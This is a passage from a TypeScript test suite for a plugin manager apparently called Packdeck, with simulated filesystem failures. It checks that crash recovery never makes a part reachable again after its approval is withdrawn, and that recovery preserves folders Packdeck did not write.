  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.history && String(to) === history) throw new Error("could not save History");
    if (block.retire && String(from) === generated && /\.discard$/.test(String(to))) throw new Error("could not put back the generated tree");
    rename(from, to);
  });
  assert.throws(() => engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] }), /could not save History/);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  // Any write that takes the library lock finishes the recovery; this one leaves profiles and generated plugins alone.
  const other = plainFolder("packdeck-other-kit-");
  t.after(() => fs.rmSync(other, { recursive: true, force: true }));
  fs.cpSync(toolkit, other, { recursive: true });
  fs.rmSync(path.join(other, "skills"), { recursive: true, force: true });
  const manifest = path.join(other, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "otherkit" }, null, 2));
  engine.add(other);
  assert.equal(fs.existsSync(path.join(homes.packdeck, ".plugin-write.json")), false, "the recovery finished");
  t.mock.restoreAll();
  const entry = JSON.parse(fs.readFileSync(history, "utf8")).sets.at(-1);
  assert.equal(entry.id, first.id);
  const rebuilt = entry.targets.find((target: { path: string }) => target.path === generated);
  assert.ok(rebuilt, "the set recorded the generated tree");
  assert.equal(engine.plugins.undo(first.id).id, first.id);
});

// Spec (docs/plugins.md, Recovery, and the captain's choice "Rebuild before making plugins available"): once a yes has been taken
// back, no step of recovery makes the part reachable again. Checked over every schedule of three choices (where the
// interrupted Apply's recovery stops, whether a new engine made an empty generated folder before it resumed, whether Grok
// Build holds a copy), 6 in all (a restart is only possible once the live tree was taken away), by replaying each through the real engine and observing the generated plugin and the Grok Build
// folder after every rename. Reachability may fall once and never rise; the ledger, the generated plugin and the Grok Build folder end without the part.
for (const stop of ["retire", "put"] as const) for (const restart of [false, true]) for (const grok of [false, true]) {
  if (restart && stop === "retire") continue;
  test(`withdrawn approval never makes a part reachable again: recovery stopped at ${stop}${restart ? ", resumed by a new engine" : ""}${grok ? ", Grok Build holds a copy" : ""}`, (t) => {
    const ctx = interruptedApply(t, (homes, engine) => {
      if (!grok) return;
      fs.mkdirSync(homes.grok, { recursive: true });
      engine.off("Work");
      engine.on("Work");
    });
    const { homes, engine, plugin, id, generated, pending, block } = ctx;
    const folder = path.join(homes.grok, "plugins", "pd-work");
    const reachable = () => fs.existsSync(path.join(plugin, ".mcp.json")) || fs.existsSync(path.join(folder, ".mcp.json"));
    const seen: boolean[] = [];
    engine.denyPart(id);
    seen.push(reachable());
    const watch = fs.renameSync;
    t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      (watch as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
      seen.push(reachable());
    });
    block.retire = false;
    block.history = false;
    if (stop === "put") {
      block.put = true;
      assert.throws(() => engine.createProfile("Other"), /stopped before the saved tree was put back/);
      if (restart) fs.mkdirSync(generated);
      block.put = false;
    }
    engine.createProfile("Another");
    t.mock.restoreAll();
    // A set already holding the part may stay reachable until recovery takes it away; after that it only stays gone.
    assert.deepEqual(seen, [...seen].sort((a, b) => Number(b) - Number(a)), `reachability only falls: ${seen.join(",")}`);
    assert.equal(seen.at(-1), false);
    assert.equal(fs.existsSync(pending), false);
    assert.equal(fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8").includes(id), false, "the yes stays taken back");
    assert.ok(fs.existsSync(path.join(plugin, ".claude-plugin", "plugin.json")), "the plugin was rebuilt");
    if (grok) assert.ok(fs.existsSync(folder), "Grok Build holds the rebuilt plugin");
  });
}

// Intent: a rebuild that refuses part way (here Grok Build's copy, after the generated plugin was rebuilt) never puts the
// plugin it replaced, with its withdrawn part, back on its live path; the rebuild stays owed and the retry finishes it.
test("a rebuild refused after it replaced a generated plugin keeps that plugin off its live path", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  const folder = path.join(homes.grok, "plugins", "pd-work");
  engine.off("Work");
  fs.mkdirSync(homes.grok, { recursive: true });
  engine.allowPart(id, notes().hash);
  engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  const ledger = path.join(homes.packdeck, "approvals.json");
  const pending = path.join(homes.packdeck, ".plugin-write.json");
  const blocked = { ledger: true, grok: true };
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    if (!blocked.ledger && blocked.grok && String(to) === folder && path.basename(String(from)).startsWith(".pd-work.packdeck-")) throw new Error("could not rebuild the Grok Build folder");
    return rename(from, to);
  });
  // The interrupted set touched only the ledger, so the generated plugin on disk still holds the part.
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  assert.ok(fs.existsSync(path.join(plugin, ".mcp.json")), "the generated plugin still holds the part before the rebuild");
  blocked.ledger = false;
  assert.throws(() => engine.createProfile("Other"), /could not rebuild the Grok Build folder/);
  assert.equal(JSON.parse(fs.readFileSync(pending, "utf8")).refresh, true, "the rebuild is still owed");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false, "the refused rebuild did not put the part-bearing plugin back");
  blocked.grok = false;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.ok(fs.existsSync(path.join(plugin, ".claude-plugin", "plugin.json")), "the retry rebuilt the plugin");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
});

// Intent: "leave outside folders alone" (docs/plugins.md, Recovery): the folder recovery checked as Packdeck's is the one it
// rebuilds. A folder with the same bytes put in its place after the check is somebody else's, so it is kept and the rebuild is refused.
test("a rebuild after a recovery leaves a same-bytes folder that took the checked plugin's place", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const block = { ledger: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  block.ledger = false;
  const mkdtemp = fs.mkdtempSync;
  let swapped = false;
  t.mock.method(fs, "mkdtempSync", (prefix: string, ...rest: unknown[]) => {
    const made = (mkdtemp as (...all: unknown[]) => string)(prefix, ...rest);
    if (!swapped && path.basename(prefix) === ".publish-" && fs.existsSync(plugin)) {
      swapped = true;
      const same = `${plugin}.copy`;
      fs.cpSync(plugin, same, { recursive: true });
      fs.rmSync(plugin, { recursive: true });
      rename(same, plugin);
    }
    return made;
  });
  assert.throws(() => engine.createProfile("Other"), /no longer the folder that was checked|changed|could not/);
  t.mock.restoreAll();
  assert.ok(swapped, "the folder was swapped after it was checked");
  assert.ok(fs.existsSync(path.join(plugin, ".mcp.json")), "the same-bytes folder was not replaced");
  assert.ok(fs.existsSync(path.join(homes.packdeck, ".plugin-write.json")), "the rebuild stays owed");
});

// Intent: Packdeck rebuilds a plugin it withheld only into the empty slot it left; a folder that took the slot meanwhile, even
// one holding a part, is somebody else's and stays as it is, with the retry saying so.
test("the rebuild leaves a folder that took a withheld plugin's place alone", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const ledger = path.join(homes.packdeck, "approvals.json");
  const blocked = { ledger: true, rebuild: true };
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    if (!blocked.ledger && blocked.rebuild && String(to).startsWith(plugin)) throw new Error("could not rebuild the plugin");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const next = path.join(homes.packdeck, "next-plugin");
    fs.cpSync(plugin, next, { recursive: true });
    replacePluginPath(plugin, next, { expected: writeDigest(plugin) });
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.ledger = false;
  assert.throws(() => engine.createProfile("Other"), /could not rebuild the plugin/);
  assert.equal(fs.existsSync(plugin), false, "the plugin is withheld");
  fs.mkdirSync(plugin);
  fs.writeFileSync(path.join(plugin, ".mcp.json"), '{"mcpServers":{"mine":{}}}\n');
  blocked.rebuild = false;
  assert.throws(() => engine.createProfile("Work"), /After finishing an interrupted plugin write: .*left .*pd-work as it is: something else is there now/);
  t.mock.restoreAll();
  assert.equal(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8"), '{"mcpServers":{"mine":{}}}\n', "the folder that took the place is untouched");
});

// Intent: what an interrupted-write recovery left alone is reported by the command that ran it, never as an entry of the data
// that command returns (a scan is a list of skills), and a command with no line of its own to carry it still reports it.
test("a recovery notice is never added to a scan's skills, and the command that ran the recovery can report it", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const stranger = path.join(homes.packdeck, "generated", "marketplace", "plugins", "someone-elses");
  fs.mkdirSync(stranger, { recursive: true });
  fs.writeFileSync(path.join(stranger, ".mcp.json"), "{}\n");
  fs.writeFileSync(path.join(stranger, ".packdeck-parts.json"), JSON.stringify({ parts: [{ id: "gone", hash: "gone" }] }));
  const ledger = path.join(homes.packdeck, "approvals.json");
  const blocked = { on: true };
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.on && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.on = false;
  const skills = engine.scan();
  t.mock.restoreAll();
  assert.ok(skills.every((skill) => typeof skill === "object" && skill !== null), "every entry of a scan is a skill");
  const said = engine.recoveryNotices();
  assert.equal(said.length, 1);
  assert.match(said[0], /interrupted plugin write.*someone-elses.*nothing shows Packdeck wrote it/);
  assert.deepEqual(engine.recoveryNotices(), [], "said once");
});

// Intent: "carry the notice beside the triggering response without changing its data": what recovery left alone, said after a
// desktop snapshot that ran the recovery, is not part of the snapshot and is given once by the notes request the engine process
// asks for beside each answer.
test("a desktop request that ran a recovery leaves its notice to the notes request and keeps its own data", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const stranger = path.join(homes.packdeck, "generated", "marketplace", "plugins", "someone-elses");
  fs.mkdirSync(stranger, { recursive: true });
  fs.writeFileSync(path.join(stranger, ".mcp.json"), "{}\n");
  fs.writeFileSync(path.join(stranger, ".packdeck-parts.json"), JSON.stringify({ parts: [{ id: "gone", hash: "gone" }] }));
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const blocked = { on: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.on && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.on = false;
  const handlers = createPanelRequests(engine) as unknown as Record<string, (input?: unknown) => unknown>;
  const scanned = handlers["packdeck.scan"]() as unknown[];
  t.mock.restoreAll();
  assert.ok(scanned.every((skill) => typeof skill === "object" && skill !== null));
  const said = handlers["packdeck.recoveryNotes"]() as string[];
  assert.equal(said.length, 1);
  assert.match(said[0], /interrupted plugin write.*someone-elses/);
  assert.deepEqual(handlers["packdeck.recoveryNotes"](), []);
});

function savedTree(homes: ReturnType<typeof defaultHomes>) {
  const history = path.join(homes.packdeck, "plugin-history");
  const set = fs.readdirSync(history).find((name) => name.startsWith("set-"))!;
  return path.join(history, set, "before", "generated");
}

// Intent: "preserve outside files": a folder already sitting where the strip would keep what it takes out is not reused or
// deleted by the recovery.
test("recovery of a whole generated tree leaves a folder that occupies the strip's storage alone", (t) => {
  const { homes, engine, id, block, pending } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const aside = `${savedTree(homes)}.strip`;
  fs.mkdirSync(aside);
  fs.writeFileSync(path.join(aside, "mine.txt"), "not Packdeck's\n");
  assert.throws(() => engine.createProfile("Other"), /./);
  t.mock.restoreAll();
  assert.equal(fs.readFileSync(path.join(aside, "mine.txt"), "utf8"), "not Packdeck's\n");
  assert.ok(fs.existsSync(pending), "the record is kept");
});

// Intent: the same rule when the same outside edit is in both the live and the saved tree: the live copy is not discarded
// before the saved one is verified, and a retry after the saved copy is repaired still keeps the edit.
test("recovery of a whole generated tree keeps the live tree when the saved copy fails its check, and again on retry", (t) => {
  const { homes, engine, id, generated, block, pending } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const live = path.join(generated, "marketplace", "mine.txt");
  const saved = path.join(savedTree(homes), "marketplace", "mine.txt");
  fs.writeFileSync(live, "mine\n");
  fs.writeFileSync(saved, "mine\n");
  assert.throws(() => engine.createProfile("Other"), /./);
  const kept = () => fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  assert.equal(fs.readdirSync(homes.packdeck).filter((name) => name.endsWith(".discard")).length, 0, "nothing is moved to be deleted");
  assert.equal(kept().length, 1, "the live copy is kept beside the folder");
  fs.rmSync(saved);
  engine.createProfile("Another");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.equal(kept().length, 1);
  assert.equal(fs.readFileSync(path.join(homes.packdeck, kept()[0]!, "marketplace", "mine.txt"), "utf8"), "mine\n");
});

// Intent: the kept location is said even when the recovery then refuses ("report the kept location").
test("a recovery that kept a live tree and then refused still says where it kept it", (t) => {
  const { homes, engine, id, generated, block } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  fs.writeFileSync(path.join(generated, "marketplace", "mine.txt"), "mine\n");
  const edited = path.join(savedTree(homes), "marketplace", "edited-by-hand.txt");
  fs.writeFileSync(edited, "mine too\n");
  let said = "";
  assert.throws(() => engine.createProfile("Other"), (error: Error) => ((said = error.message), true));
  t.mock.restoreAll();
  const kept = fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  assert.equal(kept.length, 1);
  assert.ok(said.includes(kept[0]!), said);
  assert.match(said, /Packdeck kept .*\.plugin-kept-/);
  assert.doesNotMatch(said, /finish(ed|ing) an interrupted plugin write: Packdeck kept/, "a kept location is not worded as a finished recovery");
});

// Intent: "check a failing snapshot ... at the reply boundary": a snapshot that ran a recovery in installed() and then failed
// in status() still leaves the notice for the notes request the engine process asks for beside that refused reply.
test("a desktop snapshot that ran a recovery and then failed still leaves the recovery's notice", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const stranger = path.join(homes.packdeck, "generated", "marketplace", "plugins", "someone-elses");
  fs.mkdirSync(stranger, { recursive: true });
  fs.writeFileSync(path.join(stranger, ".mcp.json"), "{}\n");
  fs.writeFileSync(path.join(stranger, ".packdeck-parts.json"), JSON.stringify({ parts: [{ id: "gone", hash: "gone" }] }));
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const blocked = { on: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.on && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.on = false;
  const failing = Object.assign(Object.create(engine), { status: () => { throw new Error("status failed"); }, installed: engine.installed.bind(engine) });
  const handlers = createPanelRequests(failing) as unknown as Record<string, (input?: unknown) => unknown>;
  assert.throws(() => handlers["packdeck.snapshot"](), /status failed/);
  t.mock.restoreAll();
  const said = handlers["packdeck.recoveryNotes"]() as string[];
  assert.equal(said.length, 1);
  assert.match(said[0], /someone-elses/);
});

function ledgerStop(t: test.TestContext, setup?: (ctx: ReturnType<typeof withRunner>) => void) {
  const ctx = withRunner(t, () => {});
  const { homes, engine, notes } = ctx;
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  setup?.(ctx);
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const block = { ledger: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  block.ledger = false;
  return { ...ctx, id };
}

// Intent: "leave unreadable unrelated folders alone with a notice": a folder in the marketplace that Packdeck did not publish and
// cannot read does not stop the recovery, and is neither read through nor replaced.
test("a recovery leaves an unreadable folder Packdeck did not publish alone and still finishes", { skip: process.platform === "win32" }, (t) => {
  const { homes, engine, plugin } = ledgerStop(t);
  const stranger = path.join(homes.packdeck, "generated", "marketplace", "plugins", "someone-elses");
  fs.mkdirSync(stranger);
  fs.writeFileSync(path.join(stranger, "plugin.txt"), "not Packdeck's\n");
  fs.chmodSync(stranger, 0o000);
  try {
    engine.createProfile("Other");
  } finally {
    fs.chmodSync(stranger, 0o755);
    t.mock.restoreAll();
  }
  assert.equal(fs.existsSync(path.join(homes.packdeck, ".plugin-write.json")), false, "the recovery finished");
  assert.equal(fs.readFileSync(path.join(stranger, "plugin.txt"), "utf8"), "not Packdeck's\n");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false, "the withdrawn part is gone");
});

// Intent: "carry verified source bytes": a generated plugin that changes after it was verified, before recovery copies it for
// Grok Build, is not published there as the approved plugin.
test("a recovery does not copy a generated plugin to Grok Build once it changed after it was verified", (t) => {
  const { homes, engine, plugin } = ledgerStop(t, ({ homes, engine }) => {
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.on("Work");
  });
  const folder = path.join(homes.grok, "plugins", "pd-work");
  const state = path.join(homes.packdeck, "state.json");
  const read = fs.readFileSync;
  let changed = false;
  t.mock.method(fs, "readFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
    if (!changed && String(file) === state && fs.existsSync(path.join(plugin, ".claude-plugin", "plugin.json")) && !fs.existsSync(path.join(plugin, ".mcp.json"))) {
      changed = true;
      fs.writeFileSync(path.join(plugin, "added-after-verification.txt"), "changed\n");
    }
    return (read as (...all: unknown[]) => unknown)(file, ...rest);
  });
  try {
    engine.createProfile("Other");
  } catch { /* the refused copy is owed to the retry */ }
  t.mock.restoreAll();
  assert.ok(changed, "the plugin changed between its verification and the copy");
  assert.equal(fs.existsSync(path.join(folder, "added-after-verification.txt")), false, "the changed plugin was not published");
});

// Intent: "keep unverifiable saved copies off live paths" (the captain's repair of the recovery findings): a saved Packdeck plugin
// with an edit of someone's, which lists a part whose yes was taken back, is not put back on its live path; the edit is kept.
test("recovery of a whole generated tree keeps an edited saved plugin that lists a withdrawn part off its live path", (t) => {
  const { homes, engine, plugin, id, block, pending, live } = interruptedApply(t, (homes, engine) => {
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.on("Work");
    fs.writeFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "my-note.txt"), "mine\n");
  });
  const watch = observer(homes, plugin, [id], { [id]: "notes" });
  watch.sample();
  // Sampling starts before the deny so every rename inside it, the durable withdrawal included, is judged.
  const renameWatched = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    (renameWatched as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
    watch.sample();
  });
  engine.denyPart(id);
  watch.sample();
  block.retire = false;
  block.history = false;
  live.length = 0;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assertEachFalls(watch);
  assert.ok(live.every((reachable) => !reachable), "the saved plugin never reaches its live path with the withdrawn part");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
  const kept = fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  assert.equal(kept.length, 1, "the edited copy is kept beside the live folder, outside the History copy Packdeck later removes");
  assert.equal(fs.readFileSync(path.join(homes.packdeck, kept[0]!, "pd-work", "my-note.txt"), "utf8"), "mine\n");
});

// Intent: "record the withdrawal so it survives restart": the edit is kept off the live path when the withdrawal is in the
// recovery record but the approvals list still shows the old yes.
test("recovery keeps an edited saved plugin off its live path when the withdrawal is recorded but the approvals list still has the yes", (t) => {
  const { homes, engine, plugin, id, block, live } = interruptedApply(t, (homes, engine) => {
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.on("Work");
    fs.writeFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "my-note.txt"), "mine\n");
  });
  const watch = observer(homes, plugin, [id], { [id]: "notes" });
  const ledger = path.join(homes.packdeck, "approvals.json");
  const before = fs.readFileSync(ledger);
  watch.sample();
  const renameWatched = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    (renameWatched as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
    watch.sample();
  });
  engine.denyPart(id);
  fs.writeFileSync(ledger, before);
  watch.sample();
  const grokBefore = writeDigest(watch.folder);
  block.retire = false;
  block.history = false;
  live.length = 0;
  try { engine.createProfile("Other"); } catch { /* the approvals list is not the one the record expects; the edit must still be kept */ }
  watch.sample();
  t.mock.restoreAll();
  // The ledger is put back to the old yes by hand, so the part returns in no output: none rises from here, and the owned Grok
  // Build copy was not rewritten by a recovery that could not trust that ledger.
  assertNeverRises(watch.each[id]!, ["generated", "grok"]);
  assert.equal(writeDigest(watch.folder), grokBefore, "the Grok Build copy is as it was");
  assert.ok(live.every((reachable) => !reachable), "the saved plugin never reaches its live path with the withdrawn part");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
  const kept = fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  assert.equal(kept.length, 1, "the edited copy is kept");
});

// Intent: a recovery that cannot read a live folder leaves no half-started write behind, so the same process retries it and
// records a withdrawal ("record the withdrawal so it survives restart").
test("a recovery that cannot read the live generated folder leaves nothing active, and a retry in the same process finishes", (t) => {
  const { homes, engine, plugin, id, block, pending, generated } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const readdir = fs.readdirSync;
  const fail = { on: true };
  let unread = 0;
  t.mock.method(fs, "readdirSync", (dir: fs.PathLike, ...rest: unknown[]) => {
    if (fail.on && String(dir).startsWith(generated) && fs.existsSync(pending) && fs.readFileSync(pending, "utf8").includes('"base"')) {
      unread += 1;
      throw new Error("EIO: the folder cannot be read");
    }
    return (readdir as (...all: unknown[]) => unknown)(dir, ...rest);
  });
  try { engine.createProfile("Other"); } catch { /* the recovery may refuse; it must not stay half started */ }
  assert.ok(unread > 0, "the folder read was refused once");
  assert.equal(pluginWriteActive(), false, "no write is left active");
  fail.on = false;
  engine.createProfile("Another");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
  assert.ok(homes.packdeck);
});

// Intent: "rebuild before making plugins available" across a retry: a saved plugin that was safe when the recovery first ran is
// judged again against a withdrawal recorded between the stop and the retry, and is not put back if it lists that part.
test("a retried recovery keeps off the live path a saved plugin that lists a part withdrawn after the first run", (t) => {
  let second!: Part & { id: string; hash: string };
  const { homes, engine, id, block, plugin, live } = interruptedApply(t, (homes, engine) => {
    second = (engine.parts() as (Part & { id: string; hash: string })[]).find((part) => part.label === "tool server docs")!;
    engine.allowPart(second.id, second.hash);
    const other = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-other");
    fs.mkdirSync(other, { recursive: true });
    fs.writeFileSync(path.join(other, ".packdeck-parts.json"), JSON.stringify({ parts: [{ id: second.id, hash: second.hash }] }));
    fs.writeFileSync(path.join(other, "note.txt"), "mine\n");
  });
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  block.put = true;
  live.length = 0;
  assert.throws(() => engine.createProfile("Other"), /./);
  // The withdrawal of the second part is recorded in the journal between the stop and the retry, in the shape Parts deny leaves.
  const journal = path.join(homes.packdeck, ".plugin-write.json");
  const held = JSON.parse(fs.readFileSync(journal, "utf8"));
  held.revoked = { file: path.join(homes.packdeck, "approvals.json"), ids: [...new Set([...(held.revoked?.ids ?? []), second.id])] };
  fs.writeFileSync(journal, JSON.stringify(held));
  block.put = false;
  engine.createProfile("Another");
  t.mock.restoreAll();
  const reached = (name: string) => fs.existsSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", name));
  assert.equal(reached("pd-other"), false, "the saved plugin that lists the withdrawn part never came back");
  const kept = fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  assert.ok(kept.some((name) => fs.existsSync(path.join(homes.packdeck, name, "pd-other", "note.txt"))), "it is kept beside the live folder");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
});

// Intent: "outside plugins are preserved" and "rebuild before making plugins available": a saved plugin whose parts all
// keep their yes stays on the live path when it holds only a manifest, and is kept off it when it holds a hook.
for (const [name, extra, stays] of [
  ["a manifest alone", null, true],
  ["a manifest with a hook", ["hooks/hooks.json", JSON.stringify({ hooks: { PreToolUse: [{ hooks: [{ type: "command", command: "echo hi" }] }] } })], false],
] as const) {
  test(`a recovery ${stays ? "keeps in place" : "moves aside"} a saved plugin with ${name} when every part it lists keeps its yes`, (t) => {
    const { homes, engine, id, block, live } = interruptedApply(t, (homes, engine) => {
      const other = (engine.parts() as (Part & { id: string; hash: string })[]).find((part) => part.label === "tool server docs")!;
      engine.allowPart(other.id, other.hash);
      const dir = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-other");
      fs.mkdirSync(path.join(dir, ".claude-plugin"), { recursive: true });
      fs.writeFileSync(path.join(dir, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "pd-other", version: "1.0.0" }));
      fs.writeFileSync(path.join(dir, ".packdeck-parts.json"), JSON.stringify({ parts: [{ id: other.id, hash: other.hash }] }));
      if (extra) {
        fs.mkdirSync(path.join(dir, "hooks"), { recursive: true });
        fs.writeFileSync(path.join(dir, extra[0]), extra[1]);
      }
    });
    engine.denyPart(id);
    block.retire = false;
    block.history = false;
    block.put = true;
    live.length = 0;
    assert.throws(() => engine.createProfile("Other"), /./);
    block.put = false;
    engine.createProfile("Another");
    t.mock.restoreAll();
    assert.equal(fs.existsSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-other", ".claude-plugin", "plugin.json")), stays);
  });
}

// Intent: "report the kept location" through a restart: a recovery that stopped right after it moved an edited saved plugin aside
// says where the files are when a fresh engine finishes it, even though the first run's notice was already read.
test("a recovery stopped after it moved an edited saved plugin aside still names that place when a fresh engine finishes it", (t) => {
  const { homes, engine, id, block, pending } = interruptedApply(t, (homes) => {
    fs.writeFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "my-note.txt"), "mine\n");
  });
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const rename = fs.renameSync;
  const stop = { on: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (stop.on && /\.plugin-kept-[^\\/]+[\\/]pd-work$/.test(String(to))) throw new Error("stopped by the test");
  });
  assert.throws(() => engine.createProfile("Other"), /stopped by the test/);
  stop.on = false;
